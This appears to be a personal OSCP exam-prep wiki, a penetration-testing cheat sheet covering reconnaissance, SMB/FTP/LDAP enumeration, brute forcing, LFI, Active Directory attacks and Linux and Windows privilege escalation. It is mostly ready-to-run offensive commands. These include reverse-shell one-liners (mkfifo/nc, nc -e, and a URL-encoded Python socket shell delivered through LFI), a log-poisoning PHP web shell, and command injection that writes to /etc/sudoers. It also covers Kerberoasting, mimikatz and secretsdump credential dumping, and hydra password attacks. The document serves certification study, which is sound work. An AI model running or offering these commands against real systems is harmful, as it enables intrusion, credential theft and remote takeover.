Welcome to the OSCP wiki!
----------------------------
# autoscan at first
`sudo env "PATH=$PATH" autorecon 192.168.195.248`
(meanwhile, try “ `rustscan -a <IP> -- -sV -A `”)

see nmap port report:
find 
```
- os info
- host info 
- domain info:  
e.g
in http-title

- find service version info
```

# initial recon
-->

SNMP (udp 161)
```
snmpwalk -v 2c -c public 192.168.190.149 NET-SNMP-EXTEND-MIB::nsExtendOutputFull
snmpbulkwalk -c public -v2c 192.168.182.149 . --》 里面包含的信息比autorecon的多。。比如password
```


ftp via anonymouse
- if we can login, try upload a reverse file .
- the default dic for anonymouse connection is “/var/ftp” → may be useful in LFI attack
-  we can also upload files with the same file name as we've known and see if we can get reverse shell from the target
- -- e.g 
                      “product-control” file:       `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 192.168.45.220 1234 > /tmp/f`
                      “web-control” file:        ` nc -e /bin/sh 192.168.45.220 1235`
- Bruteforce for username and password `hydra -C /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt ftp://192.168.243.183`
    
53/port dns:
- `dig axfr @<DNS_IP>`


139, 445/port SMB:
```

enum4linux -a target_ip
smbmap -u null -p "" -H 192.168.198.55 -P 445 -r 2>&1 
crackmapexec smb 192.168.50.242 --shares

nmap -script smb-vuln* -p 139,445 -oN smb-vuln-scan $IP

crackmapexec smb 192.168.50.242 -u john -p "password#12" --shares
smbclient //active.htb/Replication  (access a share dir as anonymous user)

## list all files on a shared dir(e.g. Password Audit)
smbclient //192.168.241.175/'Password Audit' --user='V.Ventz%HotelCalifornia194!' -c 'recurse;ls'
```

rpc ports:
- `rpcclient -U '' -N 192.168.241.175` and input"enumdomusers"`


If we succcessfuly login to SMB or FTP
- try upload a reverse file 
-  we can also upload files with the same file name as we've known and see if we can get reverse shell from the target
- -- e.g 
                      product-control:      ` rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|bash -i 2>&1|nc 192.168.45.220 1234 > /tmp/f`
                      web-control:         `nc -e /bin/sh 192.168.45.220 1235`

google for exploit
- e.g. How to exploit port 6667


access web service via browser, 
- check source code:   Title, credentials info,  cms version info, etc
- check CMS version from Burp suite (response header or body),   help page, etc
- wordpress enumeration:  
    https://github.com/WDavid404/OSCP/issues/5#issuecomment-1872680572

   ` wpscan --url http://192.168.198.55/shenzi --enumerate p --plugins-detection aggressive  (only scan the most popular plugins)  `                 
   ` wpscan --url http://192.168.198.55/shenzi -e ap,at,u --plugins-detection aggressive -t 20 (will scan all plugins, very consume time!!!)`
 

check /robots.txt
sometimes, we need to bypass user-agent restirction (e.g. only search engine can access robots.txt):
 ` curl  --user-agent “Google/1.0” <IP>:<port>/robots.txt`

### 113 port： Pentesting Ident
`ident-user-enum 192.168.202.60 22 53 113 5432 8080 10000 (---> use ports those are openning on the target host)`

### feroxbuster/gobuster/ffuf/dirb for http web service
To find sub-dir/page: 
- `gobuster dir -U admin -P admin -w /usr/share/wordlists/dirb/common.txt -u http://192.168.120.73/svn`  (use username and password info)
- `gobuster dir -w /usr/share/wordlists/dirb/common.txt -u http://192.168.181.221 -t 5 -b 400,403,404`
- `gobuster dir -w /usr/share/dirbuster/wordlists/directory-list-lowercase-2.3-medium.txt -u http://$IP:80 -t 42 -b 400,403,404 --exclude-length 2166`
- 【search file】`gobuster dir -w /usr/share/wordlists/dirb/common.txt -u http://192.168.131.241:8080 -t 5 -b 400,403,404 -x .zip,.txt,.git,.md,.pdf`
- `ffuf -w /usr/share/dirbuster/wordlists/directory-list-lowercase-2.3-medium.txt -t 100 -u http://$IP/FUZZ -fs 0`
,
To find subdomin/vhost enumeration
- `gobuster vhost -u https://mysite.com -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt `
-  `ffuf -c -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://oscp.exam/ -H "Host: FUZZ.oscp.exam" -fw 5338 | grep --color=auto 200 -fs 0`
-→ after finding,  eidt /etc/hosts file and added this subdomain on the same line

To search for zip, backup files: 
` feroxbuster -u https://oscp.example.com:8443 -k -C 404  -x zip -B`

Add** "X-Forwarded-for:localhost"** and use proxy (burp suite)
`"X-Forwarded-for:localhost"`

### XXE (XML External Entity) vulnerability
```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY example SYSTEM "file:///etc/passwd"> ]>
```

### get creadentials info
1. crack username and credentials (hash or password)
2. get id_rsa 

### get leak NTML hash
`sudo responder -I tun0 -v`
After uploading a file (e.g.malicious file to leak NTML hash), we can get NTML hash info in responder 

### get extra info from pdf, photos
```
-  exiftool -a -u PDF_NAME.pdf
- exiftool xxxx.jpg
- steghide extract -sf filename.jpg
```

###  decode secret file or string:   cat secret.txt | base64 -d


### FTP brute force
`hydra -C /usr/share/seclists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt ftp://192.168.243.183
`
### SSH brute force (weak password policy)
```
hydra -L user -P /usr/share/wordlists/rockyou.txt ssh://$IP -V 
hydra -L user -P user ssh://$IP -V -u                  (check if user and password are same)
hydra -L user -P user ssh://$IP -V 
hydra -l gaara -P /usr/share/wordlists/rockyou.txt ssh://192.168.163.142:22
```

or  when you don't have user info
`nmap -p 22 --script ssh-brute.nse <target> -vvv`


## case: AD set, Active Directory 

### 389/tcp LDAP
- `ldapsearch -H ldap://192.168.241.122  -x -s base namingcontexts `
- `ldapsearch -H ldap://192.168.241.122 -x -b"DC=hutch,DC=offsec"`
- `ldapsearch -x -H ldap://192.168.241.122 -D 'hutch\username' -w 'password' -b 'dc=hutch,dc=offsec' "(ms-MCS-AdmPwd=*)" ms-MCS-AdmPwd`

### Try to get user info from AD as anonymouse
- GetNPUsers.py DC1.DC2/ -dc-ip $IP
- impacket-GetUserSPNs -request -dc-ip <domain url or ip> <domain host name>   (as anonymouse user request)
 e.g. GetNPUsers.py htb.local/ -dc-ip forest.htb -request

```
 
### If we got one or some username/password, we can try:
 make a userlist and password list
- [On kali] netexec (instead of crackmapaexec), impacket-GetNPUsers/GetNPUsers.py, impacket-GetUserSPNs，targetedKerberoast.py, secrets-dump  to get more users' hash info. 
- [On kali] upload file/ntlm_theft and responder 
- [In a windows machine] mimikatz, Invoke-Kerberoast.ps1
- [On kali] impacket-psexec: login to the host as admin

### Try impacket-GetUserSPNs and impacket-GetNPUsers
 impacket-GetUserSPNs -request -dc-ip 172.16.214.10 MEDTECH.com/leon (PWD: rabbit:))    
 --> get administartor hash info
   john --wordlist=/usr/share/wordlists/rockyou.txt admin.txt  to crack hash
  Note: try using best64.rule on hashcat `hashcat -m <hash-type> -a 0 <hashes-file> /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule`

 impacket-GetNPUsers  -request -dc-ip 172.16.193.10 -outputfile hashes.asreproast medtech.com/joe:password  

#### Try kerbrute   
kerbrute  -domain hokkaido-aerospace.com -dc-ip 192.168.184.40 -users /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -t 100

#### Use username, password or hash info (Should try BOTH with and without --local-auth)
`netexec winrm 10.10.167.140-142 -u 'tom_admin' -H '4979d69d4ca66955c075c41cf45f24dc' --continue-on-success （不需要指定domain也可以，会用默认的domain）`
`netexec smb 192.168.1.0-28 -u usernames(user list) -p passwords(password list) --continue-on-success`
`netexec winrm 192.168.1.0-28 -u usernames -p passwords --local-auth  --continue-on-success`
`netexec smb 192.168.1.0-28 -u ~/file_containing_usernames -p ~/file_containing_passwords `

#### must run in a domain user. otherwise it will output error msg.
powershell -ep bypass
PS C:\Users\Public> import-module ./Invoke-Kerberoast.ps1
PS C:\Users\Public> Invoke-Kerberoast -erroraction silentlycontinue -OutputFormat Hashcat | Select-Object Hash | Out-File -filepath hash.txt -Width 8000

#### Use admin NTLM hashes to authenticate/login to the target.
impacket-psexec <domain>/administrator:"<password>"@192.168.246.189
impacket-psexec -hashes 000000000000000000000000000000000:8d7a47a6f9f66b97b1bae4178747494 joe@172.16.206.11

#### After pwnd DC, dcsync to dump hash info
# -just-dc: Extract only NTDS.DIT (NTLM hashes and kerberos keys).
impacket-secretsdump -just-dc example.local/username:password@<dc-ip>
# -just-dc-ntlm: Extract only NTDS.DIT data (NTLM hashes only).
impacket-secretsdump -just-dc-ntlm example.local/username:password@<dc-ip>
```

### Try using bloodhound  as the one of last methods
https://github.com/WDavid404/OSCP/issues/5#issuecomment-2266691234
one example: 
 https://daemonexala.medium.com/hack-the-box-forest-without-metasploit-tjnulls-list-for-oscp-3260e035a4bd
 
 
 
## Use reverse shell
- RCE exploit
- upload file to FTP,  web page
---> 
some case: we cannot upload aspx file,instead, we can upload a web.config file
web.config file could execute code. Let’s craft a web.config file with the sample code as below, and put the code to download and execute a powershell script that we will be hosting on our own http server. 
 
 
- FLI 
try:   
```
../../../../../../../../../etc/passwd
/var/log/auth.log
../../../../var/log/apache2/access.log
../../home/<user>/.ssh/id_rsa
../../home/<user>/.ssh/id_ecdsa 

# check ssh config
../../../etc/ssh/sshd_config

../../../../../../inetpub/wwwroot/web.config

```


e.g.
```
192.168.224.80/console/file.php?cmd=whoami
(
other cases:
$IP:8593/index.php?book=../../../var/log/apache2/access.log&cmd=id
$IP:8593/index.php?book=../../../var/log/apache2/access.log&&cmd=id
$IP:8593/index.php?book=../../../var/log/apache2/access.log?cmd=id
$IP:8593/index.php?book=../../../var/log/apache2/access.log;cmd=id
)

http://192.168.224.80/console/file.php?file=/etc/passwd
http://192.168.167.80/console/file.php?file=/var/log/auth.log&cmd=id 
curl http://192.168.167.80/console/file.php?file=/var/log/auth.log&cmd=python3%20-c%20%27import%20socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((%22192.168.45.204%22,4444));os.dup2(s.fileno(),0);%20os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import%20pty;%20pty.spawn(%22sh%22)%27

e.g1. if we have file.php URL, we can try: 
ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-big.txt -u http://192.168.210.80/console/file.php?FUZZ= -t 100  -fs 0
OR
ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-big.txt -u http://192.168.210.80/console/file.php?FUZZ -t 100  -fs 0
OR
ffuf -w /usr/share/wordlists/directory-list-lowercase-2.3-medium.txt -t 100 -u http://$IP/secret/evil.php?FUZZ=/etc/passwd -fs 0
OR
ffuf -w /usr/share/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-big.txt -u http://192.168.210.80/console/file.php?FUZZ=../../../../../../../../../../etc/passwd -t 100  -fs 0
```


- php wrapper (https://notchxor.github.io/oscp-notes/2-web/LFI-RFI/)
e.g.
```
php://filter/convert.base64-encode/resource=../../../../../../../../etc/passwd
http://localhost/include.php?page=php://filter/convert.base64-encode/resource=secret.inc
http://localhost/include.php?page=php://filter/read=convert.base64-encode/resource=secret.inc
http://localhost/include.php?page=php://filter/resource=/etc/passwd

php://filter/convert.base64-encode/resource=index
php://filter/convert.base64-encode/resource=index.php
```

 - cron job on web page
-  SQL injection 
 
 - log poisoning
 nc -nv ip 22     (22 port--> SSH log poisoning)
anyword/<?php system($_GET['cmd']); ?>
 
 
 3306/port mysql
hydra -l root -P /urs/share/wordlists/rockyou.txt mysql://192.168.226.118



============================= 
# PE phase
## both for linux and windows
check  wp-config.php file (/var/www/html)
e.g. `cat wp-config.php | grep DB`


 
## PE for linux standalone
auto enum tool
`linpeas -a` --> search keywork "intersting" and "Interesting"
 
manual enum check
```
id (check if user belong to “docker” or “lxd” group or something)
sudo -l (check what commands current user can run with sudo privilege)
cat /etc/passwd | grep bash ()
cat /etc/crontab (cronjobs running)
ls -al /etc/cron*
cat .bash_history (passwords saved in history)
env (passwords saved in environment variable)
uname -ar (kernel exploits)
cat /etc/*-release (kernel exploits)
ss -tulnp (check for any potential services running)   ---------> curl 127.0.0.1:<port>  
getcap -r / 2>/dev/null (capabilities)
find / -perm -u=s -type f 2>/dev/null (SUID)
find / -perm -g=s -type f 2>/dev/null (SGID)
sudo --version (public exploits)
ls -la /etc/passwd (writable /etc/passwd)
ls -la /etc/shadow (writeable /etc/shadow)
ps aux | grep -i "root" --color=auto

find / -name cronlog 2>/dev/null          ----- check cron job log info
find / -writable 2>/dev/null                
find / -perm -o+w -type f 2>/dev/null | grep /proc -v        --- checck writable files under  /proc dir

### check if there is any config file on the following dirs.
/var/www/

### search interesting files
find / -name *backup*.zip -type f 2>/dev/null

cd /home
#grep -rnH "password" .
grep -rinE '(password|username|user|pass|key|token|secret|admin|login|credentials)' .

cd /var/www/
grep -rnH "password" .
#grep -rinE '(password|username|user|pass|key|api|token|secret|admin|login|credentials)' .

#find .dat file contains SHA string: 
find /opt/ofbiz/runtime/data/derby/ofbiz/seg0 -type f -name “*.dat” -exec grep “SHA” {} \;
 
#check if credentials stored in .bash_history
find /home -name .bash_history -exec cat {} \;

### check config files
/etc/phpmyadmin/config-db.php

``` 

try su to switch user to root:   `su root`,   `su` 
try `timeout 20 ./pspy64 -i 1000`
 
Abuse some tools to implement `'<username> ALL=(ALL) NOPASSWD: ALL'> /etc/sudoers ` or `chmod u+s /bin/bash`
```
- Case1:   
/usr/local/bin/log_reader "1.log&&echo 'observer ALL=(root) NOPASSWD: ALL' > /etc/sudoers"
sudo bash

- Case2:   
echo "matryoshka ALL=(ALL) NOPASSWD: ALL" >  images/sudoers.jpg
sudo ./image_tool -b images/sudoers.jpg /etc/sudoers
su

- Case3:
/usr/local/bin/log_reader "1.log;chmod u+s /bin/bash"
/bin/bash -p


- case4
if 'sudo -l --> /bin/nice /notest/*'
so, we can do as below: 
webadmin@serv:~$ echo "/bin/bash" >> root.sh
webadmin@serv:~$ chmod +x root.sh
webadmin@serv:~$ sudo /bin/nice [[/notes/../home/webadmin/root.sh]]  

```
  
## PE for windows standalone
winpeas
 ---> Search keywork "intersting" and "Interesting",  find backup (.zip) file, credential info in registry, etc
```
systeminfo
net user
net localgroup administrator

///关键文件查找
PS C:\Users\dave > Get-ChildItem -Path C:\Users -Include *log*,*backup*,*ini,*.txt,*.pdf,*.xls,*.xlsx,*.doc,*.docx -File -Recurse -ErrorAction SilentlyContinue
///kdbx文件搜索
Get-ChildItem -Path C:\ -Include *.kdbx -File -Recurse -ErrorAction SilentlyContinue

///SAM,SYSTEM文件搜索
Get-ChildItem -Path C:\Windows\system32 -Include SAM -File -Recurse -ErrorAction SilentlyContinue
Get-ChildItem -Path C:\Windows\system32 -Include SYSTEM -File -Recurse -ErrorAction SilentlyContinue

//find txt files under c:/users
c:/users > dir /s/b *.txt

//check history
cat C:\Users\Administrator(, and also check other users)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt


///priv check
whoami /priv

//// List up services runing 运行的服务一览
PS C:\Users\dave> Get-CimInstance -ClassName win32_service | Select Name,State,PathName | Where-Object {$_.State -like 'Running'}

///提取某个service的info
PS C:\Users\dave> Get-CimInstance -ClassName win32_service | Where-Object {$_.Name -like 'freeSWITCH'}

///Check if Unquoted Service Path service exist
wmic service get name,pathname |  findstr /i /v "C:\Windows\\" | findstr /i /v """    

## schedule task  task一览
PS C:\Users\steve> schtasks /query /fo LIST /v | select-string "Task To Run:"
PS c:\users\steve> get-scheduledtask

## env variables
echo $env:path ----> shows all path info without skip..
Get-ChildItem -Path Env:
Get-ChildItem -Path Env:PATH

PS C:\Users\dave> Get-LocalGroupMember administrators

PS C:\Users\dave> Get-History
PS C:\Users\dave> (Get-PSReadlineOption).HistorySavePath
PS C:\Users\dave> icacls "C:\xampp\apache\bin\httpd.exe"
PS C:\Users\dave> icacls "C:\Program Files"
PS C:\Users\dave> Restart-Service BetaService

netstat -ano   --> find local port

### pspy
https://github.com/DominicBreuker/pspy

target$ timeout 5m ./pspy64
## This will run the pspy executable and then terminate it automatically after 5 minutes. Can do with seconds too, e.g. 180s.

# show credential info
cmdkey /list

# FOR DEFAULT USER
(Get-ItemProperty -Path "HKLM:SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name DefaultUserName -ErrorAction SilentlyContinue).DefaultUserName

# FOR DEFAULT PASSWORD
(Get-ItemProperty -Path "HKLM:SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name DefaultPassword -ErrorAction SilentlyContinue).DefaultPassword

# try to find any saved credentials which is already installed on this machine like ssh putty etc
https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation#files-and-registry-credentials
## Putty Creds
#Check the values saved in each session, user/password could be there
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" 
## Putty SSH Host Keys
reg query "HKCU\Software\SimonTatham\PuTTY\SshHostKeys\"
## SSH Key in registry
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

interesting service

we can also search SAM, SYSTEM file under windows/system32 folder
then, crack them on kali -→ ` impacket-secretsdump -sam SAM -system SYSTEM LOCAL`
 
`cmd.exe /c dir /a C:\` -> show hide files and folders.

#### Abuse privileges in Windows
- [PE]SeRestorePrivilege
- [PE]SeManageVolumePrivilege --> use [SeManageVolumeExploit.exe](https://github.com/CsEnox/SeManageVolumeExploit/releases/download/public/SeManageVolumeExploit.exe)
- [PE]AlwaysInstallElevated (https://book.hacktricks.xyz/windows-hardening/windows-local-privilege-escalation)

## Lateral movement （after PE） in Active Directory
To get hash info: mimikatz tool and Rubeus.exe
```
powershell -ep bypass
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
.\mimikatz.exe "token::elevate" "lsadump::sam" "exit"

/// dcsync
mimikatz # lsadump::dcsync /user:corp\Administrator
mimikatz # lsadump::dcsync /user:corp\<username>

/// Kerberoasting
.\Rubeus.exe kerberoast /outfile:hashes.kerberoast
[option] hashcat -m 13100 <hashfile> <Wordlists> -r <rule> --force

```
To get password info:  
1.check ALL user's history info
`cat C:\Users\Administrator (and other users)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
` 

2. show credential info
`cmdkey /list`

3. find credential info in registry, etc
```
# FOR DEFAULT USER
(Get-ItemProperty -Path "HKLM:SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name DefaultUserName -ErrorAction SilentlyContinue).DefaultUserName

# FOR DEFAULT PASSWORD
(Get-ItemProperty -Path "HKLM:SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" -Name DefaultPassword -ErrorAction SilentlyContinue).DefaultPassword
```
4. we can also search SAM, SYSTEM file under windows/system32 folder
then, crack them -→  `impacket-secretsdump -sam SAM -system SYSTEM LOCAL`

THEN, Lateral movement 
check whether credetial info are avaible for lateral movement:           
`netexec winrm 10.10.167.140-142 -u 'tom_admin' -H '4979d69d4ca66955c075c41cf45f24dc' 
` 
login via winrm          
`evil-winrm  -H 4979d69d4ca66955c075c41cf45f24dc -u tom_admin  -i 10.10.167.140
` 
 login to MSSQL server:
`impacket-mssqlclient oscp.exam/sql_svc:Dolphin1@10.10.209.148 -windows-auth `
  
